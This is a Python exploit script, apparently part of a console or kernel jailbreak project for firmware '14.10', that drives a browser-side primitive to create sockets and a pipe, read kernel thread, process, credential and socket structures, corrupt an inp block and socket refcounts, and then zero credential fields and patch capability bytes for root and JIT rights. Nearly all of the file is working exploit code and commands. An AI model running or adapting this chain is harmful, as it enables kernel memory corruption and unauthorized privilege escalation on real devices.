# -*- coding: utf-8 -*-
# kprep757.py — 2026-12-19: port of probe757's 14.00 kprep (pipe2 + IPv6 UDP overlap sockets +
#   payload_args prerequisites) to 14.10 using the parked-thread kernel-call route instead of hitFd.
#
# IMPORTANT (verified 2026-12-19 on tm):
#   * socket(AF_INET6, SOCK_DGRAM, IPPROTO_UDP) is allowed ONLY BEFORE the JIT capability bytes are patched
#     into ucred (cred+0x6f=0xe0, cred+0x82=0x80). Tested after the cap patch: socket() -> -1, errno 78 ENOSYS.
#     So run `prepare` (pipe2/sockets/setsockopt) FIRST on a fresh page from seq64.sh (before root/caps).
#   * pipe2 works even after caps; fds on tm were 22/23.
#   * One parked page is spent per kernel copyout/memcpy call. This script checks the remaining free named pages
#     before each phase and aborts cleanly if there are not enough for the requested phase.
#
# Usage on a fresh page after ./seq64.sh (no root/caps yet):
#   python3 -I kprep757.py prepare        # create pipe2 + two IPv6 UDP sockets + setsockopt pair
#   python3 -I kprep757.py readchain      # read thread/proc + fd->file->socket->so_pcb->inp chain (read-only)
#   python3 -I kprep757.py write          # apply the 3 kernel writes (inp block, socket refcounts)
#   python3 -I kprep757.py caps           # apply the 14.10 root/JIT caps (needs 4 pages); do AFTER write
#   python3 -I kprep757.py all [--write]  # prepare + readchain (+ write/caps if asked)
import json, os, struct, subprocess, sys, time
sys.path.insert(0, '/tmp/v19/work')
sys.path.insert(0, '/tmp/v19/merge')
import fdlib as L
import kwalk
import run65

W = '/tmp/v19/work/'
STATE = W + 'kprep-state.json'
ROOT = os.path.abspath(os.path.join(os.path.dirname(os.path.realpath(__file__)), '..', '..', '..'))
CMD = os.path.join(ROOT, 'beacon', 'cn.js')
ST = {}


def say(s):
    print(s, flush=True)


def load():
    global ST
    ST = json.load(open(STATE)) if os.path.exists(STATE) else {}
    return ST


def save():
    json.dump(ST, open(STATE, 'w'), indent=1)


def is_k(x):
    return 0xffff800000000000 <= x <= 0xffffffffffffffff


def page_alive():
    open(CMD, 'w').write('/* none */\n')
    p = kwalk.real_send('zkOPing', 'the page', 20.0)
    say('page %s run %s' % (p.get('tag'), p.get('run')))
    return p


def js(code, label, timeout=30.0):
    return L.js(code, label, timeout)


def parse_hex(s):
    s = str(s).strip()
    neg = s.startswith('-')
    if neg:
        s = s[1:]
    v = int(s, 16) if s.lower().startswith('0x') else int(s, 0)
    return -v if neg else v


def prepare():
    load()
    p = page_alive()
    ST['run'] = p.get('run'); ST['tag'] = p.get('tag')
    js_code = r'''
zkOWh(0x400, '0000000000000000');
zkOWh(0x480, '%s');
zkOWh(0x4c0, '%s');
var r1 = await stage_second_pass([poc_syscall(687, [zkOQB(0x400), 4])], {main:true, attach:true});
var fds = zkOHex(0x400, 8);
var r2 = await stage_second_pass([poc_syscall(97, [28, 2, 17]), poc_syscall(97, [28, 2, 17])], {main:true, attach:true});
var sm = Number(BigInt.asIntN(64, r2[0])), sv = Number(BigInt.asIntN(64, r2[1]));
var out = {pipeRet: zkOHexN(r1[0]), fds: fds, sockM: zkOHexN(r2[0]), sockV: zkOHexN(r2[1]), optM: 'skip', optV: 'skip'};
if (sm >= 0 && sv >= 0) {
  var r3 = await stage_second_pass([poc_syscall(105, [sm, 41, 25, zkOQB(0x480), 24]), poc_syscall(105, [sv, 41, 46, zkOQB(0x4c0), 20])], {main:true, attach:true});
  out.optM = zkOHexN(r3[0]); out.optV = zkOHexN(r3[1]);
}
return out;
''' % (struct.pack('<6I', 20, 41, 61, 0, 0, 0).hex(), bytes(20).hex())
    v = js(js_code, 'kprep prepare: pipe2 + IPv6 UDP sockets + setsockopt', 40.0)
    say('prepare raw: %s' % v)
    if not isinstance(v, dict) or v.get('threw'):
        raise SystemExit('prepare JS failed: %s' % v)
    pipe_ret = parse_hex(v['pipeRet'])
    fds = bytes.fromhex(v['fds'])
    p0, p1 = struct.unpack('<II', fds[:8])
    sm = parse_hex(v['sockM']); sv = parse_hex(v['sockV'])
    om = parse_hex(v['optM']); ov = parse_hex(v['optV'])
    ST.update(pipeRet=pipe_ret, pipe0=p0, pipe1=p1, master=sm, victim=sv, optM=om, optV=ov, prep=True)
    save()
    say('prepared: pipe2 ret=%d fds=%d,%d; sockets=%d,%d; setsockopt=%d,%d' % (pipe_ret, p0, p1, sm, sv, om, ov))
    if pipe_ret != 0 or p0 <= 0 or p1 <= 0:
        raise SystemExit('pipe2 failed')
    if sm < 0 or sv < 0:
        raise SystemExit('socket() failed (on 14.10 this is ENOSYS after the JIT cap bytes; must run on a fresh pre-caps page)')
    if om != 0 or ov != 0:
        raise SystemExit('setsockopt failed')


def free_rows():
    return run65.free(run65.state())


def require_pages(n, what):
    rows = free_rows()
    say('%s: %d free named pages available, need %d: %s' % (what, len(rows), n, [p for p, v in rows]))
    if len(rows) < n:
        raise SystemExit('NOT ENOUGH PAGES for %s: need %d, have %d' % (what, n, len(rows)))


def call_read(src, n, label):
    assert 0 < n <= 0x1000 and is_k(src), 'bad kernel read %#x %#x' % (src, n)
    say('=== copyout %#x len %#x (%s)' % (src, n, label))
    r = subprocess.run([sys.executable, 'run65.py', 'call', hex(src), hex(n), 'copyout'],
                       stdout=subprocess.PIPE, stderr=subprocess.STDOUT, timeout=180)
    out = r.stdout.decode('utf8', 'replace')
    if r.returncode != 0 or 'call PASSED' not in out:
        say('\n'.join(out.splitlines()[-12:]))
        raise SystemExit('copyout failed: %s' % label)
    st = json.load(open(W + 'fd18-state.json'))
    b = L.pieces(int(st['DST']), n)
    if b == b'\x5a' * n:
        raise SystemExit('copyout returned unchanged buffer')
    say('  got %s' % b[:24].hex())
    return b


def call_memcpy(dst, data, label):
    assert 0 < len(data) <= 0x1000 and is_k(dst), 'bad kernel write %#x %d' % (dst, len(data))
    rows = free_rows()
    if not rows:
        raise SystemExit('no free named page for write %s' % label)
    p, v = rows[0]
    base = v['base']
    L.poke(p, 0x2600, bytes(data))
    assert L.peek(p, 0x2600, len(data)) == bytes(data), 'staging readback mismatch'
    say('=== memcpy %#x <- %#x len %#x via page %d (%s)' % (dst, base + 0x2600, len(data), p, label))
    r = subprocess.run([sys.executable, 'run65.py', 'call', hex(base + 0x2600), hex(len(data)), 'memcpy', hex(dst)],
                       stdout=subprocess.PIPE, stderr=subprocess.STDOUT, timeout=180)
    out = r.stdout.decode('utf8', 'replace')
    if r.returncode != 0 or 'call PASSED' not in out:
        say('\n'.join(out.splitlines()[-12:]))
        raise SystemExit('memcpy failed: %s' % label)
    say('  write passed')


def get_thread():
    load()
    rows = free_rows()
    if not rows:
        raise SystemExit('no free named pages')
    p, v = rows[0]
    q = struct.unpack('<8Q', L.peek(p, 0x3a40, 0x40))
    thread = q[6]
    say('pcb peek page %d: thread=%#x' % (p, thread))
    assert is_k(thread), 'thread pointer not kernel'
    return thread


def readchain():
    load()
    require_pages(15, 'readchain + write reserve') if '--strict' in sys.argv else require_pages(12, 'readchain')
    if not ST.get('prep'):
        raise SystemExit('run prepare first (sockets must be created BEFORE JIT caps)')
    thread = get_thread()
    d = call_read(thread, 0x200, 'thread struct')
    proc = struct.unpack_from('<Q', d, 0x8)[0]
    cred = struct.unpack_from('<Q', d, 0x140)[0]
    say('proc=%#x cred=%#x' % (proc, cred))
    assert is_k(proc) and is_k(cred)
    ST.update(thread=thread, proc=proc, cred=cred); save()

    pfd = struct.unpack('<Q', call_read(proc + 0x48, 8, 'proc->p_fd'))[0]
    say('p_fd=%#x' % pfd); assert is_k(pfd); ST['pfd'] = pfd; save()
    fdfiles = struct.unpack_from('<Q', call_read(pfd, 0x20, 'p_fd->fd_files'), 0)[0]
    say('fd_files=%#x' % fdfiles); assert is_k(fdfiles); ST['fd_files'] = fdfiles; save()
    page = call_read(fdfiles, 0x1000, 'fd table page')
    def slot(fd):
        off = 8 + fd * 0x30
        assert off + 8 <= len(page), 'fd %d slot out of page' % fd
        return struct.unpack_from('<Q', page, off)[0]
    file_m = slot(ST['master']); file_v = slot(ST['victim']); file_p0 = slot(ST['pipe0'])
    say('file slots: m=%#x v=%#x pipe0=%#x' % (file_m, file_v, file_p0))
    for x in (file_m, file_v, file_p0):
        assert is_k(x)
    ST.update(file_m=file_m, file_v=file_v, file_p0=file_p0); save()

    def fdata(slotp, name):
        d = call_read(slotp, 0x40, name + ' struct')
        vals = struct.unpack('<8Q', d)
        fdata_, fops = vals[0], vals[1]
        say('  %s: f_data=%#x f_ops=%#x cred=%#x q4=%#x q5=%#x' % (name, fdata_, fops, vals[2], vals[4], vals[5]))
        assert is_k(fdata_)
        return fdata_
    sock_m = fdata(file_m, 'file_m'); sock_v = fdata(file_v, 'file_v')
    pipe_obj = fdata(file_p0, 'file_pipe0')
    say('sock_m=%#x sock_v=%#x pipe_obj(kPipeFile)=%#x' % (sock_m, sock_v, pipe_obj))
    ST.update(sock_m=sock_m, sock_v=sock_v, pipe_obj=pipe_obj); save()

    def socket_fields(sockp, name):
        d = call_read(sockp, 0x40, name + ' socket')
        vals = struct.unpack('<8Q', d)
        cnt8, pcb = vals[0], vals[3]  # qword at +0x18
        say('  %s: cnt8=%#x pcb(+0x18)=%#x' % (name, cnt8, pcb))
        assert is_k(pcb)
        return cnt8, pcb
    cnt_m, pcb_m = socket_fields(sock_m, 'sock_m')
    cnt_v, pcb_v = socket_fields(sock_v, 'sock_v')
    ST.update(cnt_m=cnt_m, cnt_v=cnt_v, pcb_m=pcb_m, pcb_v=pcb_v); save()

    def pcb_inp(pcbp, name):
        d = call_read(pcbp, 0x160, name + ' pcb')
        inp = struct.unpack_from('<Q', d, 0x120)[0]
        say('  %s: inp(+0x120)=%#x' % (name, inp))
        assert is_k(inp)
        return inp
    inp_m = pcb_inp(pcb_m, 'pcb_m')
    inp_v = pcb_inp(pcb_v, 'pcb_v')
    ST.update(inp_m=inp_m, inp_v=inp_v); save()

    blk = call_read(inp_m + 0x10, 0xc0, 'inp_m +0x10..0xd0 (contains old tclass at +0xc0)')
    ST['blk_hex'] = blk.hex(); save()
    old_tc = struct.unpack_from('<Q', blk, 0xb0)[0]
    say('old_tclass(%#x)=%#x' % (inp_m + 0xc0, old_tc))
    say('CHAIN_OK: proc=%#x cred=%#x pipe_fds=%d,%d sockets=%d,%d pipe_obj=%#x' % (
        proc, cred, ST['pipe0'], ST['pipe1'], ST['master'], ST['victim'], pipe_obj))


def write_chain():
    load()
    if not ST.get('inp_m'):
        raise SystemExit('run readchain first')
    require_pages(3, '3 kernel writes')
    blk = bytearray.fromhex(ST['blk_hex'])
    old_tc = struct.unpack_from('<Q', blk, 0xb0)[0]
    new_tc = (old_tc & 0xffffffff00000000) | 0x13370000
    struct.pack_into('<Q', blk, 0xb0, new_tc)
    # inpM+0x10 <- inpV+0x10 (pointer value)
    struct.pack_into('<Q', blk, 0x0, ST['inp_v'] + 0x10)
    call_memcpy(ST['inp_m'] + 0x10, bytes(blk), 'inp_m block (+0x10..+0xd0)')
    cm = (ST['cnt_m'] & 0xffffffff00000000) | ((ST['cnt_m'] & 0xffffffff) + 1)
    cv = (ST['cnt_v'] & 0xffffffff00000000) | ((ST['cnt_v'] & 0xffffffff) + 1)
    call_memcpy(ST['sock_m'], struct.pack('<Q', cm), 'sock_m refcount/cnt')
    call_memcpy(ST['sock_v'], struct.pack('<Q', cv), 'sock_v refcount/cnt')
    ST['written'] = True; save()
    say('WRITE_OK: inpM=%#x old_tclass=%#x new_tclass=%#x socket_counts=%#x->%#x, %#x->%#x' % (
        ST['inp_m'], old_tc, new_tc, ST['cnt_m'], cm, ST['cnt_v'], cv))


def caps():
    load()
    if not ST.get('cred'):
        raise SystemExit('readchain first to get cred')
    if not ST.get('written'):
        say('WARNING: caps before write_chain (kprep sockets must already exist)')
    require_pages(4, 'root/caps (4 calls)')
    cred = ST['cred']
    def run_call(args):
        r = subprocess.run([sys.executable, 'run65.py', 'call'] + [str(a) for a in args],
                           stdout=subprocess.PIPE, stderr=subprocess.STDOUT, timeout=180)
        out = r.stdout.decode('utf8', 'replace')
        if r.returncode != 0 or 'call PASSED' not in out:
            say('\n'.join(out.splitlines()[-12:]))
            raise SystemExit('call failed: %s' % args)
        say('  %s ok' % args[2])
    run_call([0, 24, 'bzero', hex(cred + 4)])
    run_call([0, 4, 'bzero', hex(cred + 0x124)])
    for val, dst, name in ((0xe0, cred + 0x6f, 'cap+6f'), (0x80, cred + 0x82, 'cap+82')):
        rows = free_rows()
        p, v = rows[0]
        L.poke(p, 0x2600, bytes([val])); assert L.peek(p, 0x2600, 1) == bytes([val])
        run_call([hex(v['base'] + 0x2600), 1, 'memcpy', hex(dst)])
    ST['caps'] = True; save()
    say('CAPS_OK: root/write applied to cred=%#x' % cred)


if __name__ == '__main__':
    cmd = sys.argv[1] if len(sys.argv) > 1 else ''
    if cmd == 'prepare':
        prepare()
    elif cmd == 'readchain':
        readchain()
    elif cmd == 'write':
        write_chain()
    elif cmd == 'caps':
        caps()
    elif cmd == 'all':
        prepare()
        readchain()
        if '--write' in sys.argv:
            write_chain()
        if '--caps' in sys.argv:
            caps()
    else:
        print(__doc__ or 'steps: prepare | readchain | write | caps | all [--write] [--caps]')
